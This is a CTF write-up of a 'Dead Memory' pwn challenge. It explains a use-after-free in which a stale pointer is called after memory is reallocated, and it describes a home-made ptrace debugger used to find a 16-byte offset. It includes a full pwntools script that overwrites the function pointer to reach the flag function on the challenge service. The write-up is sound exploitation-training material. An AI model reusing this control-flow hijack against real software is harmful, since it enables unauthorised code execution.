# Dead Memory

**CTF:** EyesOpenCTF26 ("The Convergence")
**Category:** Pwn
**Difficulty:** marked "INSANE" by the challenge itself
**Points:** 600
**Status:** Solved

## Challenge

"In a sealed sublevel beneath an industrial facility, Anchor survives 209 manual restarts: one badge, 03:00–04:00. An unrostered lone worker keeps it alive; NORA-7 finds lost realities held open and treated as valid, still addressable." I read this almost literally as a description of a **Use-After-Free**: something "freed" (a lost reality) still "held open" and "treated as valid, still addressable" about as direct a hint as this CTF ever gave me.

I was given a stripped, statically-linked x86-64 ELF (`challenge`), a `Dockerfile`/`docker-compose.yml` for a local replica, a `gateway.sh` script checking a per-session token before handing off the connection, and a `solve.py` skeleton using `pwntools`.

## Recon

```
checksec: No canary, NX enabled, No PIE, Partial RELRO, statically linked
```

No canary and no PIE together meant I could hijack control flow with fixed, predictable addresses if I found the right bug  but reading `main` didn't turn up an obvious stack overflow the one `read()` call is correctly bounded at exactly the size of its destination buffer. The binary was statically linked against musl libc, which I recognized from the distinctive disassembly pattern of its `malloc`/`free` internals  a different allocator than glibc's, with its own chunk-reuse behavior I'd need to keep in mind.

A plain `strings` pass turned up a hardcoded stand-in flag directly: `EOC{the_real_flag_is_on_the_service}` the README had already told me this local copy prints a placeholder while the live service prints the real flag once the same exploit lands there. I traced that string's address back to its only reference in the disassembly and found the **`win` function** at `0x401176`a short function that just `puts()`s the flag. It's never called anywhere in the program's normal flow, which made it my target.

## The actual vulnerability

Disassembling `main` (found by tracing from `_start` through the `rdi` argument passed into `__libc_start_main`), the binary's own strings basically narrated the bug to me:

```
"Safe action executed."
"Write to new object (64 bytes): "
"Calling via stale pointer..."
```

The sequence:

1. `ptr1 = malloc(0x40)` — allocate a 64-byte object.
2. `ptr1[0] = 0x401139` — set its first 8 bytes to a function pointer (the "safe" handler, which just prints "Safe action executed.").
3. Write `"hello"` at `ptr1 + 8`.
4. `free(ptr1)` — the object is freed, but the program keeps the local variable holding its old address around.
5. `ptr2 = malloc(0x40)` — allocate a second 64-byte object right after freeing a same-size chunk exactly the situation where most allocators (musl included) hand back the just-freed memory.
6. Print the write prompt, then `read(0, ptr2, 0x40)` — read up to 64 bytes of my own input into that reused memory.
7. `call [ptr1]` — dereference the now-stale `ptr1` and call through whatever's sitting at its start. Since that physical memory has been reused and I just wrote to it, I control what gets called.

## My first attempt  and why it crashed

My first try placed `win`'s address at byte offset 0 of the 64-byte input, assuming `ptr2` and `ptr1` would be the exact same address the simplest possible model of "the allocator reused the freed chunk." It crashed with SIGSEGV every single time, even when I sent back the original, unmodified safe-handler address unchanged. That was the clue that told me the problem wasn't my target address but rather it was my assumption about the memory layout.

## Debugging without GDB

No `gdb` was available in my working environment, and no `strace`/`ltrace` either. Rather than keep guessing blind, I scripted an equivalent debugger from scratch using the pure-Python `python-ptrace` library:

- Forked the target, called `ptrace_traceme()` in the child before `execv`, and redirected its stdin through a controlled pipe so I could inject input at an exact moment.
- Set breakpoints at the two `malloc` return addresses, and at the instructions right before/after the vulnerable indirect call.
- Got breakpoint handling right after an initial attempt looped on the same breakpoint without progress the working pattern: `desinstall(set_ip=True)` to step past my own byte-patch, `singleStep()` to execute the real instruction, then re-arm and continue.
- Injected my payload into the piped stdin right between the two `malloc` calls completing, so I could read the real, live addresses of both allocations straight out of registers.

This showed me the real relationship: `ptr2` sits exactly `0x10` (16 bytes) **below** `ptr1` not the same address at all. So control over `ptr1`'s function-pointer slot, from the perspective of the 64-byte buffer I was writing into `ptr2`, actually starts at offset `0x10`, not offset `0` the first 16 bytes of my input land harmlessly before `ptr1`'s own start.

## Exploit

```python
from pwn import ELF, context, p64, remote
import sys

TOKEN = "<per-session token from the challenge portal>"
LOCAL_PORT = 13370
exe = ELF("./challenge", checksec=False)
context.binary = exe
WIN = 0x401176

def connect():
    if len(sys.argv) >= 3:
        host, port = sys.argv[1], int(sys.argv[2])
        io = remote(host, port, ssl=True, sni=host)
    else:
        io = remote("127.0.0.1", LOCAL_PORT)
    io.sendlineafter(b"Token: ", TOKEN.encode())
    return io

def main():
    io = connect()
    io.recvuntil(b"Write to new object (64 bytes): ")
    # win's address has to land at offset 0x10, not offset 0 —
    # ptr2 (what I write into) sits 0x10 bytes BEFORE ptr1
    # (the pointer the program actually calls through).
    payload = b"A" * 16 + p64(WIN) + b"A" * (0x40 - 16 - 8)
    assert len(payload) == 0x40
    io.send(payload)
    print(io.recvall(timeout=5).decode(errors="replace"))

if __name__ == "__main__":
    main()
```

I ran this locally first against the replica to confirm the logic (it prints the stand-in flag), then against the real host over TLS with a fresh session token:

```bash
python3 solve.py ctf-proxy-<...>.pwn.ctf.ctffactory.com 10000
```

<details>
<summary>🚩 Flag (click to reveal)</summary>

The local replica is designed to print a stand-in value (`EOC{the_real_flag_is_on_the_service}`) — the genuine flag only comes back from the live remote service once the same exploit runs against it with a valid session token.
</details>

## Why this one stuck with me

This was the one challenge in the whole competition that genuinely needed dynamic analysis rather than pure static reading and the one place where a reasonable, plausible-sounding first guess (assume the freed and reused chunks are the identical address) turned out to be wrong in a way only live register inspection could tell me, not more careful disassembly. The lesson I'm taking forward: when an allocator's exact reuse behavior matters for an exploit to land, I verify the real addresses at runtime rather than assuming "reuses the freed chunk" means "returns the identical pointer value." The actual offset here 16 bytes wasn't something I could have confidently predicted from the disassembly alone.


**Thank you for reading, hope you learned something,** 
**Please if yo have any suggestions or ideas or anything to add, drop it in the comments, I will be glad to here your pov and learn too.**
**Happy hacking!**